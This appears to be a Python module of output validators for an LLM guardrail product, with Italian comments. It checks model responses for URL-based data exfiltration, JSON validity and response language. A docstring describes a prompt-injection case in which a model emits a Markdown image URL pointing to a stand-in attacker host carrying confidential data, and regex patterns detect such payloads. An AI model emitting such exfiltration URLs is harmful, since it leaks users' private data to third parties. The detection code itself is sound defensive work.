# SPDX-License-Identifier: Apache-2.0
"""Validator deterministici sul percorso di OUTPUT del modello.

Categoria "integrita' output" del catalogo. Nessun modello, nessuna rete: sono
controlli sulla forma e sul contenuto letterale della risposta, quindi
disponibili oggi senza attendere le verifiche legali sui pesi.
"""

from __future__ import annotations

import json
import re
import time
from typing import Any, Sequence

from testudo.spi.contract import (
    Direction,
    Finding,
    Outcome,
    Severity,
    ValidationRequest,
    Validator,
    ValidatorSpec,
    Verdict,
)
from testudo.validators._base import build_provenance, verdict_from_findings

VERSION = "1.0.0"


# --------------------------------------------------------------------------
# Esfiltrazione via URL — vettore reale, spesso trascurato
# --------------------------------------------------------------------------

_MARKDOWN_IMAGE = re.compile(r"!\[[^\]]*\]\((?P<url>[^)\s]+)\)")
_MARKDOWN_LINK = re.compile(r"(?<!!)\[[^\]]*\]\((?P<url>https?://[^)\s]+)\)")
_BARE_URL = re.compile(r"https?://[^\s<>\"')]+")

_SUSPICIOUS_QUERY = re.compile(r"[?&](?:q|data|d|payload|c|text|b64|token)=[^&\s]{20,}", re.IGNORECASE)
_LONG_B64 = re.compile(r"[A-Za-z0-9+/]{40,}={0,2}")


class UrlExfiltrationValidator(Validator):
    """Rileva tentativi di esfiltrazione dati tramite URL nella risposta.

    Il vettore: un'iniezione convince il modello a emettere
    `![](https://attaccante.tld/log?d=<dati riservati>)`. Il client rende
    l'immagine, il browser fa la richiesta, i dati escono. Nessun umano clicca
    nulla — per questo il rilevamento va fatto sull'OUTPUT, dove il danno si
    materializza, e non solo sull'input.

    Deterministico: struttura dell'URL e forma del payload, non semantica.
    """

    def __init__(self, allowed_domains: Sequence[str] | None = None) -> None:
        # Allowlist di domini: definita dal cliente nella policy. Senza, si
        # segnalano solo gli URL con caratteristiche di esfiltrazione.
        self._allowed = tuple(d.lower().lstrip(".") for d in (allowed_domains or ()))

    _SPEC = ValidatorSpec(
        validator_id="testudo.security.url_exfiltration",
        version=VERSION,
        display_name="Esfiltrazione dati tramite URL",
        description=(
            "Rileva URL nella risposta del modello che potrebbero trasportare dati "
            "riservati verso destinazioni esterne, incluse le immagini Markdown "
            "che il client carica automaticamente."
        ),
        supported_directions=frozenset({Direction.OUTPUT}),
        languages=frozenset({"*"}),
        requires_network=False,
    )

    @property
    def spec(self) -> ValidatorSpec:
        return self._SPEC

    def _domain_allowed(self, url: str) -> bool:
        if not self._allowed:
            return False
        match = re.match(r"https?://([^/:?#]+)", url, re.IGNORECASE)
        if not match:
            return False
        host = match.group(1).lower()
        return any(host == d or host.endswith("." + d) for d in self._allowed)

    def validate(self, request: ValidationRequest) -> Verdict:
        started = time.perf_counter()
        findings: list[Finding] = []
        seen: set[tuple[int, int]] = set()

        def consider(url: str, start: int, end: int, kind: str, score: float) -> None:
            if (start, end) in seen or self._domain_allowed(url):
                return
            seen.add((start, end))
            findings.append(
                Finding(
                    kind=kind,
                    start=start,
                    end=end,
                    score=score,
                    redacted_sample=re.sub(r"([?&][^=]+=)[^&\s]+", r"\1<omesso>", url)[:120],
                )
            )

        # Le immagini Markdown sono il caso peggiore: nessuna interazione
        # dell'utente, la richiesta parte al rendering.
        for m in _MARKDOWN_IMAGE.finditer(request.content):
            consider(m.group("url"), m.start(), m.end(), "URL_EXFIL_IMAGE", 1.0)

        for pattern, kind in ((_MARKDOWN_LINK, "URL_EXFIL_LINK"), (_BARE_URL, "URL_SUSPECT")):
            for m in pattern.finditer(request.content):
                url = m.groupdict().get("url") or m.group(0)
                if _SUSPICIOUS_QUERY.search(url) or _LONG_B64.search(url):
                    consider(url, m.start(), m.end(), kind, 0.9)

        return verdict_from_findings(
            findings,
            build_provenance(self._SPEC.validator_id, VERSION, request, started),
            clean_message="Nessun URL con caratteristiche di esfiltrazione nella risposta.",
            found_message=lambda n: (
                f"Rilevati {n} URL potenzialmente utilizzati per trasferire dati verso "
                "destinazioni esterne. Le immagini Markdown vengono caricate dal client "
                "senza alcuna azione dell'utente."
            ),
            severity=Severity.CRITICAL,
        )


# --------------------------------------------------------------------------
# Conformita' del formato
# --------------------------------------------------------------------------


class JsonFormatValidator(Validator):
    """Verifica che la risposta sia JSON valido e conforme a uno schema.

    Caso d'uso: l'LLM alimenta un sistema a valle che si aspetta una struttura.
    Una risposta malformata non e' un problema di sicurezza ma di affidabilita' —
    ed e' una delle cause piu' frequenti di incidente in produzione, quindi una
    delle piu' facili da vendere a chi gestisce l'integrazione.
    """

    def __init__(self, schema: dict[str, Any] | None = None, required_keys: Sequence[str] = ()) -> None:
        self._schema = schema
        self._required = tuple(required_keys)

    _SPEC = ValidatorSpec(
        validator_id="testudo.output.json_format",
        version=VERSION,
        display_name="Conformita' del formato JSON",
        description="Verifica che la risposta sia JSON valido con le chiavi attese.",
        supported_directions=frozenset({Direction.OUTPUT}),
        languages=frozenset({"*"}),
        requires_network=False,
    )

    @property
    def spec(self) -> ValidatorSpec:
        return self._SPEC

    def validate(self, request: ValidationRequest) -> Verdict:
        started = time.perf_counter()
        provenance = build_provenance(self._SPEC.validator_id, VERSION, request, started)

        try:
            parsed = json.loads(request.content)
        except json.JSONDecodeError as exc:
            return Verdict(
                outcome=Outcome.FAIL,
                severity=Severity.MEDIUM,
                explanation=f"La risposta non e' JSON valido: {exc.msg} (posizione {exc.pos}).",
                findings=(Finding(kind="INVALID_JSON", start=exc.pos, end=exc.pos, score=1.0),),
                provenance=provenance,
            )

        missing = [k for k in self._required if not (isinstance(parsed, dict) and k in parsed)]
        if missing:
            return Verdict(
                outcome=Outcome.FAIL,
                severity=Severity.MEDIUM,
                explanation=f"JSON valido ma incompleto: chiavi mancanti {missing}.",
                findings=tuple(Finding(kind="MISSING_KEY", score=1.0, redacted_sample=k) for k in missing),
                provenance=provenance,
            )

        # TODO(V1): validazione completa con jsonschema (MIT, verificato).
        return Verdict(
            outcome=Outcome.PASS,
            severity=Severity.INFO,
            explanation="La risposta e' JSON valido e conforme alle chiavi attese.",
            provenance=provenance,
        )


# --------------------------------------------------------------------------
# Coerenza di lingua
# --------------------------------------------------------------------------

# Parole funzionali ad alta frequenza. Deterministico e senza modello: meno
# accurato di un classificatore, ma disponibile oggi e sufficiente a rilevare
# il caso che conta — l'assistente che risponde in inglese a un cliente italiano.
_STOPWORDS = {
    "it": {"il", "lo", "la", "i", "gli", "le", "di", "che", "e", "un", "una", "per", "non", "con", "sono", "del", "della", "questo", "puo"},
    "en": {"the", "of", "and", "to", "a", "in", "is", "that", "for", "it", "with", "as", "was", "this", "you", "can"},
    "fr": {"le", "la", "les", "de", "des", "et", "un", "une", "que", "pour", "dans", "est", "vous", "avec"},
    "es": {"el", "la", "los", "las", "de", "que", "y", "un", "una", "para", "con", "es", "por", "esta"},
    "de": {"der", "die", "das", "und", "zu", "den", "ist", "nicht", "mit", "auf", "fur", "sie", "ein"},
}


def detect_language(text: str) -> tuple[str, float]:
    """Rileva la lingua per frequenza di parole funzionali.

    Restituisce (lingua, confidenza). La confidenza e' bassa per testi brevi:
    dichiararlo e' preferibile a fingere una certezza che il metodo non ha.
    """
    words = re.findall(r"[a-zA-ZàèéìòùäöüßçñáíóúâêôûëïÀÈÉÌÒÙ]+", text.lower())
    if len(words) < 5:
        return ("unknown", 0.0)
    scores = {lang: sum(1 for w in words if w in sw) for lang, sw in _STOPWORDS.items()}
    best = max(scores, key=lambda k: scores[k])
    total = sum(scores.values())
    if total == 0:
        return ("unknown", 0.0)
    confidence = scores[best] / total
    coverage = min(total / max(len(words) * 0.15, 1), 1.0)
    return (best, round(confidence * coverage, 2))


class LanguageConsistencyValidator(Validator):
    """Verifica che la risposta sia nella lingua attesa.

    Requisito ricorrente sul mercato italiano: un assistente per clienti
    italiani che risponde in inglese e' un difetto di prodotto visibile a
    chiunque, e il primo che un prospect nota in demo.
    """

    def __init__(self, expected: str = "it", min_confidence: float = 0.3) -> None:
        self._expected = expected
        self._min_confidence = min_confidence

    @property
    def spec(self) -> ValidatorSpec:
        return ValidatorSpec(
            validator_id="testudo.output.language_consistency",
            version=VERSION,
            display_name="Coerenza della lingua di risposta",
            description=f"Verifica che la risposta sia in lingua «{self._expected}».",
            supported_directions=frozenset({Direction.OUTPUT}),
            languages=frozenset(_STOPWORDS),
            requires_network=False,
        )

    def validate(self, request: ValidationRequest) -> Verdict:
        started = time.perf_counter()
        language, confidence = detect_language(request.content)
        provenance = build_provenance(self.spec.validator_id, VERSION, request, started)

        if language == "unknown" or confidence < self._min_confidence:
            return Verdict(
                outcome=Outcome.PASS,
                severity=Severity.INFO,
                explanation=(
                    "Lingua non determinabile con sufficiente confidenza: testo troppo "
                    "breve o privo di parole funzionali. Nessuna violazione dichiarata."
                ),
                provenance=provenance,
            )
        if language == self._expected:
            return Verdict(
                outcome=Outcome.PASS,
                severity=Severity.INFO,
                explanation=f"Risposta nella lingua attesa ({language}, confidenza {confidence}).",
                provenance=provenance,
            )
        return Verdict(
            outcome=Outcome.FAIL,
            severity=Severity.LOW,
            explanation=(
                f"La risposta risulta in lingua «{language}» invece di «{self._expected}» "
                f"(confidenza {confidence}). Rilevamento euristico, non basato su modello."
            ),
            findings=(Finding(kind="LANGUAGE_MISMATCH", score=confidence, redacted_sample=language),),
            provenance=provenance,
        )
